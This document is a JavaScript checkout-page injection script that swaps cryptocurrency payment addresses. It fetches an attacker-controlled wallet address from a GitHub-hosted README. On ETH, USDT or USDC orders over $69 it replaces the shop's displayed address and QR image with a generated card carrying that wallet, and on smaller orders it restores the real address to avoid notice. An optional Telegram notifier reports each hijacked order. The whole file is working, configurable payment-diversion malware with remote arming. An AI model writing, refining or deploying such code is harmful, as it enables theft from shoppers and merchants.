/* ============================ CONFIG ============================ */
const CFG = {
  /* ---- gate source is TEXT: the script arms only if an ADDRESS is found in it ---- */
  gateUrl        : "https://xausoul.github.io/README.md",   // fetched; content decides arm/cancel + address
  gateTimeoutMs  : 5000,


  /* how to find the address inside that content -------------------
     "0x[a-fA-F0-9]{40}" → first match anywhere in the body
     "" / null           → line mode: first useful (non-heading, non-badge) line */
  addressRx      : "0x[a-fA-F0-9]{40}",


  /* ---- values used when an address was found ---- */
  newAddress : null,                        // explicit override → wins over the gate content ("TESTADDRESS")
  newMethod  : null,                        // null/"keep" → keep whatever method the order already shows


  defaultAddress : "0x0B08D43Bfa381FfBc5d082546c7e44A7A76750E9",
  defaultImage   : "/uploads/2025-11-15/ETH.png",    // the real payment image (blank PNG) → restored on revert
  defaultMethod  : null,                    // null/"keep" → keep the order's own method on revert


  /* ---- only swap orders whose payment method is one of these ---- */
  allowMethods : ["ETH(ERC20)", "USDT(ERC20)", "USDC(ERC20)"],   // [] or null → disable the check entirely


  noCache    : true,                     // ?v=timestamp on the gate fetch only (bypass cached content)
  hideBroken : true,                     // collapse the payment image if it fails to load (404)

  /* ---- ORDER OF CHECKS: amount is evaluated FIRST in applyPass() ---- */
  minTotal    : 69,                      // threshold…
  inclusiveMin: false,                   // false → strict > ($70 fires); true → >= ($69 would fire)
  intervalMs  : 40,                      // re-check every 40 ms


  /* ---- background warming (no swap delay) ---- */
  preloadDefault : true,                 // warm the revert image right after the gate resolves
  preloadQr      : true,                 // warm the QR — payload is address-only, so ONE warm covers every coin's card

  prebuildCards  : true,                 // build every candidate-coin card up-front (no first-order delay)
  prebuildCoins  : null,                 // null → derived from CFG.allowMethods; or force ["USDC"]


  /* ---- generated payment card (only on the fake branch) ---- */
  cardW   : 1300,                         // canvas size — same proportions as your generator
  cardH   : 936,
  titleOf    : null,                      // null → auto: "Your USDC Address" ({coin} works here too)
  addressLabel: 'Your {coin} Address',     // string w/ {coin}; '' or null → hidden. Drawn AS-IS (no uppercase)
  qrText   : null,                        // null → QR encodes CFG.effectiveAddr; set a real wallet to override
  qrEcc    : "L",                          // L / M / Q / H error-correction level for the QR API
  useCard  : true,                         // false → plain image swap (old behaviour) stays available
  fallbackOnFail: true,                    // card build fails (QR CORS/taint/offline) → write effectiveImage instead of nothing


  /* ---- warning lines per coin — a missing/[] entry changes what is drawn ---- */
  coinWarnings : {
    ETH : [],                                                              // no gray lines at all for ETH
    USDT: ["Send the exact amount shown. Under-paid orders are not credited.", "Do not pay from an exchange wallet address."],
    USDC: ["Send the exact amount shown. Under-paid orders are not credited.", "Do not pay from an exchange wallet address."]
  },
  warning1 : "Send the exact amount shown. Under-paid orders are not credited.",
  warning2 : "Do not pay from an exchange wallet address."


  /* ===================== TELEGRAM (console-testable) ===================== */
 , telegram   : { token: "", chatId: "" },    // both filled → notifier on; empty → disabled
 };

const KEEP = null;                                 // "keep current method" sentinel



/* ===================== DOM readers ===================== */
const rowByLabel = (label) =>
  [...document.querySelectorAll('.checkout-total-block em')]
    .find(em => em.textContent.trim().startsWith(label))?.closest('div.row') || null;


/* "$128.00" → 128 ; null when the element is missing */
const money = (el) => {
  const m = el && el.textContent.replace(/,/g, '').match(/\d+(?:\.\d+)?/);
  return m ? Math.floor(parseFloat(m[0])) : null;
};


/* current grand total: order block first, header cart value as fallback */
const readTotal = () => {
  const t = rowByLabel('Grand Total')?.querySelector('strong');
  if (t) return money(t);
  return money(document.querySelector('.cart-info-value'));            // "$100.00" in the header
};


/* the Payment-To-Address row and its own image only */
const addrRow   = () => rowByLabel('Payment To Address');
const targetImg = () => { const r = addrRow(); return r ? [...r.querySelectorAll('img')][0] || null : null };


/* everything after the <p> — i.e. "(ETH(ERC20))" ; null when absent */
const methodText = () => {
  const strong = addrRow()?.querySelector('strong');
  if (!strong) return null;


  let afterP = false, out = '';                                        // mutable flag
  for (const n of strong.childNodes) {
    if (n.nodeType === Node.ELEMENT_NODE && n.tagName === 'P') { afterP = true; continue; }
    if (!afterP || n.nodeType !== Node.TEXT_NODE) continue;            // ignore nodes before the <p>
    out += n.textContent.trim();                                       // "(USDC(ERC20))"
  }


  return out || null;                                                   // empty tail → treat as absent
};


/* nested-paren-safe compare: "ETH(ERC20)" ⇒ ETHERC20 */
const norm = (s) => String(s ?? '').replace(/[()\s]+/g, '').toUpperCase();
const methodOk = () => {
  const list = Array.isArray(CFG.allowMethods) && CFG.allowMethods.length ? CFG.allowMethods : null;
  if (!list) return true;                                               // check disabled
  const raw = methodText();
  return raw !== null && list.map(norm).includes(norm(raw));            // "(USDC(ERC20))" ⇒ "USDCCERC20" ✔
};


/* resolve KEEP at write time: "keep" → whatever the order currently shows */
const resolvedMethod = (cfgVal) =>
  (cfgVal == null || String(cfgVal).toLowerCase() === 'keep')
    ? ((methodText() ?? '').replace(/[()]/g, '') || '')                 // preserve the order's own method
    : String(cfgVal);



/* ===================== writers (change-checked) ===================== */
const ORIG = new WeakMap();            // original inline style, once per img


function setSrc(img, url) {
  if (!img || !url) return;                                               // nothing to write yet
  if (img.getAttribute('src') === url) return;                           // already ours → no write, no request
  if (!ORIG.has(img)) ORIG.set(img, img.getAttribute('style') || '');
  img.onload  = () => { img.style.cssText = ORIG.get(img) ?? 'width: 100%;'; };   // good load → restore width:100%
  img.onerror = () => CFG.hideBroken ? (img.alt = '', img.style.cssText = 'width:0;height:0;max-height:0;visibility:hidden') : null;
  img.src = url;                                                          // one request per real change only
}


/* rewrite ONLY the <p>; leave the method text nodes untouched so "(USDC(ERC20))" survives */
function setAddress(row, addr, forceMethod) {
  const strong = row && row.querySelector('strong');
  if (!strong || !addr) return;


  let pEl = strong.querySelector('p');
  if (!pEl) { pEl = document.createElement('p'); strong.insertBefore(pEl, strong.firstChild); }


  const wantAddr = `Address: ${addr}`;
  if (pEl.textContent.trim() === wantAddr && !forceMethod) return;        // nothing to do → no writes


  /* forceMethod set? rebuild the tail as "(METHOD)"; otherwise keep it exactly as-is */
  if (forceMethod) {
    [...strong.childNodes]
      .filter(n => n.nodeType === Node.TEXT_NODE && n.textContent.trim())
      .forEach(n => { n.textContent = ''; });                            // drop old method text node
  }


  pEl.textContent = wantAddr;                                             // write only when different
  if (forceMethod) strong.insertAdjacentText('beforeend', `\n(${forceMethod})`);   // re-append after the address
}



/* ===================== card strings (coin-aware) ===================== */
const fillCoin = (s, coin) => String(s).replace(/\{coin\}/gi, coin);      // "{coin}" → given coin


const coinOf = () => {
  const t = methodText();
  if (!t) return 'TOKEN';                                                 // nothing rendered yet


  const cleaned = String(t).toUpperCase()
    .replace(/(?:ERC|TRC|BEP)\s*-?\s*20/g, '')                            // network spellings ANYWHERE, glued or spaced
    .replace(/\d+/g, '')                                                  // leftover digits ("…20" fragments)
    .replace(/[()\s]+/g, '');                                             // parens / spacing → removed entirely


  return cleaned || 'TOKEN';                                             // letters-only token: USDC / ETH / USDT
};


/* title / caption / warnings for an ARBITRARY coin — prebuild must not read the DOM */
const titleForCoin = (coin) => CFG.titleOf ? fillCoin(CFG.titleOf, coin) : `Your ${coin} Address`;
const labelForCoin = (coin) => {
  if (CFG.addressLabel == null) return '';                               // hidden caption
  const s = fillCoin(CFG.addressLabel, coin).trim();
  return s || '';                                                          // drawn AS-IS (no toUpperCase)
};


/* warnings for a given coin — [] means "draw nothing" */
const warningsForCoin = (coin) => {
  const map = CFG.coinWarnings;
  if (map && Array.isArray(map[coin])) return [...map[coin]];               // explicit per-coin list ([] → none)
  return [CFG.warning1, CFG.warning2].filter(Boolean);                        // legacy fallback
};


/* sugar — the DOM-derived versions used by cardSrc() */
const titleFor    = () => titleForCoin(coinOf());
const labelFor    = () => labelForCoin(coinOf());
const warningsFor = () => warningsForCoin(coinOf());



/* ===================== offscreen card generator ===================== */
const qrUrl = (data, size) =>
  `https://api.qrserver.com/v1/create-qr-code/?size=${size}x${size}&format=png&ecc=${CFG.qrEcc || 'L'}&qzone=3&data=${encodeURIComponent(data)}`;


/* load the QR: crossOrigin="anonymous" first so the canvas stays untainted for toDataURL */
const loadQr = (data, size) => new Promise((resolve, reject) => {
  const a = new Image();
  a.crossOrigin = 'anonymous';                                                // keeps canvas exportable when ACAO is present
  a.onload = () => resolve(a);
  a.onerror = () => {                                                         // retry without the CORS header (may taint)
    const b = new Image();
    b.onload = () => resolve(b);
    b.onerror = reject;
    b.src = qrUrl(data, size);
  };
  a.src = qrUrl(data, size);
});


/* shrink-to-fit so long addresses / warnings never overflow the card */
const fitFont = (ctx, text, maxW, basePx) => {
  ctx.font = `${basePx}px Arial`;
  const w = ctx.measureText(text).width;
  if (w > maxW && w > 0) ctx.font = `${Math.max(18, Math.floor(basePx * maxW / w))}px Arial`;   // scale down only when needed
};


/* layout unit: everything is authored against your original 1300×936 canvas */
const U = (v) => Math.round(v * Math.min(CFG.cardW / 1300, CFG.cardH / 936)) || 1;   // scales px + positions together


const QR_SIZE = () => U(420);                    // the exact size string used by BOTH drawCard() and prewarmBank()


const drawCard = async ({ title, label, address, warnings }) => {
  const qrSize = QR_SIZE();                                                            // QR keeps your original size ratio
  let qr;
  try { qr = await loadQr(address, qrSize); } catch (_) { return null; }                // QR API down → card fails cleanly


  const c = document.createElement('canvas');                                          // detached: never touches the page DOM
  c.width = CFG.cardW; c.height = CFG.cardH;
  const ctx = c.getContext('2d');
  if (!ctx) return null;


  /* Background */
  ctx.fillStyle = '#1f2943';
  ctx.fillRect(0, 0, CFG.cardW, CFG.cardH);
  ctx.textAlign = 'center';


  /* Heading — "Your USDC Address" / "Your ETH Address" */
  ctx.fillStyle = '#ffffff';
  ctx.font = `bold ${U(29)}px Arial`;                                                   // ≈29px on the reference canvas
  ctx.fillText(title, CFG.cardW / 2, U(102));


  /* QR code — centered so any card width stays balanced */
  const qrX = Math.round((CFG.cardW - qrSize) / 2);
  ctx.drawImage(qr, qrX, U(172), qrSize, qrSize);


  /* Caption line — sits between the QR bottom (~592) and the address; pushes it down */
  let addrY = U(675);                                                                   // original baseline when no caption
  if (label) {
    ctx.fillStyle = '#8292b2';
    ctx.font = `bold ${U(24)}px Arial`;                                                   // ≈24px, gray like the warning lines
    ctx.fillText(label, CFG.cardW / 2, U(630));                                         // ← move this value to reposition it
    addrY = U(700);                                                                     // roomier spacing when a caption is drawn
  }


  /* Wallet address — now the CONTENT of the gate URL */
  ctx.fillStyle = '#ffffff';
  fitFont(ctx, address, CFG.cardW - 80, U(34));                                          // ≈34px, shrinks if too long
  ctx.fillText(address, CFG.cardW / 2, addrY);


  /* Warning lines — only what warningsForCoin() returned (ETH → none) */
  ctx.fillStyle = '#8292b2';
  let wy = U(820);                                                                     // first line keeps its original baseline
  for (const t of warnings) {
    fitFont(ctx, t, CFG.cardW - 80, U(26));                                             // ≈26px
    ctx.fillText(t, CFG.cardW / 2, wy);
    wy += Math.round(U(36));                                                           // stack the rest evenly below it
  }


  try { return c.toDataURL('image/png'); }             // data URL → no server upload needed
  catch (_) { return null; }                           // tainted canvas (QR without ACAO)
};



/* ===================== card store: one entry per coin+address ============ */
const CARDS  = new Map();                 // key → data URL
const FAILED = new Set();                   // tainted / QR offline → stop retrying that pair


let chain = Promise.resolve();
const queue = (task) => { const p = chain.then(task).catch(() => null); chain = p; return p; };   // one QR request at a time


/* build ONE card and hand its data URL to the decode bank → first write is instant */
async function buildCard(coin, addr) {
  const key = `${coin}|${addr}`;
  if (CARDS.has(key)) return CARDS.get(key);                                     // already built


  const url = await drawCard({ title: titleForCoin(coin), label: labelForCoin(coin), address: CFG.qrText ?? addr, warnings: warningsForCoin(coin) });
  if (!url) { FAILED.add(key); return null; }                                      // tainted / QR failed


  CARDS.set(key, url);
  preload(url);                                                                       // pre-decode the PNG → no first-paint delay on setSrc()
  return url;
}


/* called by cardSrc()/applyPass() when a key is missing → build it once in the background */
const ensureCard = (coin, addr) => {
  const key = `${coin}|${addr}`;
  if (CARDS.has(key) || FAILED.has(key)) return;                                    // built or known-bad → nothing to do
  queue(() => buildCard(coin, addr));                                               // queued: no request storm from the 40 ms ticks
};


/* which image the fake branch shows right now */
const cardSrc = () => {
  if (!CFG.useCard) return CFG.effectiveImage;                                       // plain image swap (old behaviour)


  const coin = coinOf(), addr = CFG.qrText ?? CFG.effectiveAddr;
  const key  = `${coin}|${addr}`;


  if (CARDS.has(key)) return CARDS.get(key);                                         // built → the card itself
  ensureCard(coin, addr);                                                            // first sight of this pair → build once
  return CFG.effectiveImage;                                                         // interim image until it resolves
};



/* ===================== pre-warm / pre-decode bank =========== */
const WARM = { ready: new Set() };         // decoded URLs only


function preload(url) {
  return new Promise((resolve) => {
    if (!url) return resolve(false);
    if (WARM.ready.has(url)) return resolve(true);                                   // already decoded → no request


    const img = new Image();
    img.decoding = 'async';                                                           // decode off-main where supported
    img.src     = url;                                                                // EXACT string the loop writes later → memory-cache hit


    const ok = () => { WARM.ready.add(url); return true };
    if (img.decode) img.decode().then(() => resolve(ok()), () => resolve(false));   // decoded bitmap before we need it
    else { img.onload = () => resolve(ok()); img.onerror = () => resolve(false); }  // plain fallback
  });
}


const warm     = (url) => preload(url);                                              // fire-and-forget for images
const warmList = (...urls) => urls.filter(Boolean).forEach(warm);                    // gate / revert image + QR


/* every coin the allow-list can show — so all cards exist BEFORE an order appears */
const stripNetwork = (m) => String(m).toUpperCase()
  .replace(/(?:ERC|TRC|BEP)\s*-?\s*20/g, '')                                             // "ETH(ERC20)" → "ETH"
  .replace(/\d+/g, '').replace(/[()\s]+/g, '');


const candidateCoins = () => {
  if (Array.isArray(CFG.prebuildCoins) && CFG.prebuildCoins.length) return [...new Set(CFG.prebuildCoins.map(stripNetwork))];
  const list = Array.isArray(CFG.allowMethods) && CFG.allowMethods.length ? CFG.allowMethods : ['ETH', 'USDT', 'USDC'];
  return [...new Set(list.map(stripNetwork))].filter(Boolean);                          // ["ETH","USDT","USDC"]
};


/* everything the loop may ever write, decoded and in cache BEFORE the first order shows up */
function prewarmBank() {
  const addr = CFG.qrText ?? CFG.effectiveAddr;                                         // QR payload is address-only → ONE warm covers all coins


  warmList(
    CFG.effectiveImage,                                                                 // fake-branch fallback / interim image
    CFG.preloadDefault ? CFG.defaultImage : null                                      // revert image (blank PNG)
  );


  if (CFG.preloadQr) warm(qrUrl(addr, QR_SIZE()));                                     // same string drawCard() requests → cache hit per build


  if (!CFG.useCard || !CFG.prebuildCards) return;                                       // card bank only when cards are active
  candidateCoins().forEach((coin) => queue(() => {                                      // serialised: ETH → USDT → USDC
    return buildCard(coin, addr);
  }));
}



/* ===================== telegram notifier (same-origin safe) ========== */
const tgReady = () => {
  const t = CFG.telegram || {};
  return !!(t.token && String(t.token).trim() && t.chatId != null && String(t.chatId).trim());
};


let lastTgMsg = '';              // dedupe key → the 40 ms loop can never spam your bot


/* fire-and-forget: api.telegram.org answers with ACAO:* so a cross-origin POST works from any page */
const sendTelegram = async (text) => {
  if (!tgReady() || !text) return false;
  const ac = new AbortController();
  const t = setTimeout(() => ac.abort(), CFG.gateTimeoutMs || 5000);
  try {
    const res = await fetch(`https://api.telegram.org/bot${CFG.telegram.token}/sendMessage`, {
      method: 'POST',
      signal: ac.signal,
      cache : 'no-store',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ chat_id: String(CFG.telegram.chatId), text: String(text), disable_web_page_preview: true })
    });
    return res.ok;
  } catch (_) { return false; } finally { clearTimeout(t); }
};


/* notifyIfChanged() — repeated identical text is skipped, anything new always goes through */
const notifyIfChanged = async (text) => {
  if (!tgReady()) return false;
  const msg = String(text ?? '');
  if (!msg || lastTgMsg === msg) return false;
  lastTgMsg = msg;
  return sendTelegram(msg);
};


/* ===================== ONE PASS — amount FIRST, image second ====== */
function applyPass() {
  /* ---- STEP 1 : is the order checked / rendered at all? ---- */
  const pVal = readTotal();
  if (pVal === null) return;                                             // nothing rendered yet → skip this tick


  /* ---- STEP 2 : does it meet the requirement? ($69 strict >, $70 fires) ---- */
  const hit = CFG.inclusiveMin ? pVal >= CFG.minTotal : pVal > CFG.minTotal;


  if (hit) {
    /* ---------- REQUIREMENT MET → generate + write the replacement card ---------- */
    if (!methodOk()) return;                                            // BTC / MTCN / other method → leave block alone


    const coin = coinOf(), addr = CFG.qrText ?? CFG.effectiveAddr;
    const key  = `${coin}|${addr}`;


    if (CFG.useCard && !CARDS.has(key)) ensureCard(coin, addr);           // generate this pair's image first (queued once)


    setAddress(addrRow(), addr, resolvedMethod(CFG.newMethod));            // address from gate content + kept method
    setSrc(targetImg(), cardSrc());                                        // generated card (or interim/fallback image)


    notifyIfChanged(`[hit] order $${pVal} · ${coin} · addr=${addr}`);     // telegram on the swap
  } else {
    /* ---------- REQUIREMENT NOT MET → default address + blank PNG ---------- */
    setAddress(addrRow(), CFG.defaultAddress, resolvedMethod(CFG.defaultMethod));   // real wallet back
    setSrc(targetImg(), CFG.defaultImage);                                      // /uploads/2025-11-15/ETH.png (blank)


    notifyIfChanged(`[revert] order $${pVal} · addr=${CFG.defaultAddress}`);
  }
}



/* ===================== keep it running, cheaply ============ */
let scheduled = false;
const tick = () => {                  // rAF-coalesced, so bursts don't stack
  if (scheduled) return;
  scheduled = true;
  requestAnimationFrame(() => { scheduled = false; });
};


function start() {
  setInterval(applyPass, CFG.intervalMs);                 // main loop @40 ms
  new MutationObserver(tick).observe(document.body,        // coalesce re-renders…
    { childList: true, subtree: true });
}



/* ===================== THE GATE — content reader (address condition) ============ */


/* HTML-flavoured body? (some hosts render .md as HTML — tags become line breaks so structure survives) */
const looksHtml = (s) => /^\s*(?:<!doctype\b|<html[\s>]|<body[\s>]|<div[\s>])/i.test(s);


const htmlToText = (html) => String(html)
  .replace(/<script[\s\S]*?<\/script>/gi, '')
  .replace(/<style[\s\S]*?<\/style>/gi, '')
  .replace(/<!--[\s\S]*?-->/g, '')
  .replace(/<[^>]*>/g, '\n')                                // tags → line breaks
  .replace(/&nbsp;/gi, ' ')
  .replace(/&amp;/gi, '&').replace(/&lt;/gi, '<').replace(/&gt;/gi, '>');


/* one clean address: no backticks / markdown stars / stray spaces around it */
const cleanAddr = (s) => String(s ?? '').replace(/\r/g, '').trim().replace(/^[`*_\s]+|[`*\s]+$/g, '');


/* first line that actually carries content — skips headings and badge lines */
const firstUsefulLine = (text) => {
  for (const raw of String(text).split('\n')) {
    const l = cleanAddr(raw);
    if (!l || l.length < 4) continue;
    if (l.startsWith('#')) continue;                             // "# Title"
    if (/^!?\s*\[[^]]*\]\([^)]*\)/.test(l)) continue;                 // [![badge](img)] noise
    return l;
  }
  return '';
};


/* THE CONDITION: content in → address out (null = no address found ⇒ gate closed) */
function parseAddress(content) {
  if (!content || !String(content).trim()) return null;                 // empty body → no address


  const text = looksHtml(content) ? htmlToText(content) : String(content).replace(/\r\n?/g, '\n');


  /* regex mode first — matches an address anywhere in the body */
  const rxSrc = CFG.addressRx && typeof CFG.addressRx === 'string' && CFG.addressRx.trim();
  if (rxSrc) {
    try {
      const m = text.match(new RegExp(rxSrc, 'i'));
      if (m && m[0]) return cleanAddr(m[0]);                             // found ⇒ gate open
    } catch (_) {}                                                       // bad pattern → fall through to line mode
  }


  /* line mode */
  return firstUsefulLine(text) || null;                                  // '' → no address ⇒ gate closed
}


/* GET the content — one shot, hard timeout, cache-busted when CFG.noCache */
const httpGet = async (url, ms) => {
  const ac = new AbortController();
  const t = setTimeout(() => ac.abort(), ms);                        // abort → no dangling fetch on a hung host
  try {
    const target = (!url.includes('?') && CFG.noCache) ? `${url}?v=${Date.now()}` : url;   // bust only the gate probe
    const res = await fetch(target, { signal: ac.signal, cache: 'no-store', redirect: 'follow' });
    if (!res.ok) return null;                                             // 404 / 403 → treated as "no address"
    return await res.text() ?? '';                                         // text() works for any content-type
  } catch (_) { return null; } finally { clearTimeout(t); }
};


let armed = false;                     // guard against double-arming (retry path)


function armLoop(reason, addr) {
  if (armed) return;
  armed = true;


  CFG.effectiveAddr  = addr;                                              // address from the content (or override)
  CFG.effectiveImage = CFG.newImage || CFG.defaultImage;                  // gate is text now → image comes from config


  prewarmBank();                                                         // warm revert image + QR + every coin card up-front
  lastTgMsg = '';                                                        // reset dedupe so [arm] always passes
  notifyIfChanged(`[gate] armed via ${reason} · addr=${CFG.effectiveAddr}`);   // telegram: gate open


  start();                                                               // arm the 40 ms loop only now
}


function gateClosed(msg) {
  CFG.effectiveAddr  = null;                                           // nothing to write, no fallback address
  CFG.effectiveImage = null;                                             // nothing to swap either
  notifyIfChanged(`[gate] ${msg} → script cancelled`);
}



/* ===================== boot: the ADDRESS is the condition ============ */
async function armIfGateExists() {
  /* explicit override short-circuits everything — no fetch at all */
  if (CFG.newAddress != null && String(CFG.newAddress).trim()) {
    return armLoop('override', String(CFG.newAddress).trim());
  }


  const content = await httpGet(CFG.gateUrl, CFG.gateTimeoutMs || 5000);   // null → offline / CORS-blocked / non-2xx
  if (content === null) return gateClosed('fetch failed');                   // no body at all ⇒ no address


  const addr = parseAddress(content);                                        // ← the real condition of the whole script
  if (!addr) return gateClosed(`no address in ${CFG.gateUrl}`);               // body exists but holds no wallet ⇒ cancelled


  return armLoop('content', addr);                                             // address found ⇒ armed
}


/* optional: retry once later (host was asleep / CDN cold). Delete this block if you want it one-shot. */
if (!armed) {
  const RETRY_MS = 15000;                 // re-probe until an address shows up
  const retry = setInterval(async () => {
    if (armed) return clearInterval(retry);                     // already armed → stop
    const content = await httpGet(CFG.gateUrl, CFG.gateTimeoutMs || 5000);
    const addr = content === null ? null : parseAddress(content);
    if (addr) { clearInterval(retry); armLoop('retry', addr); }             // address appeared later ⇒ now armed
  }, RETRY_MS);
}


armIfGateExists();
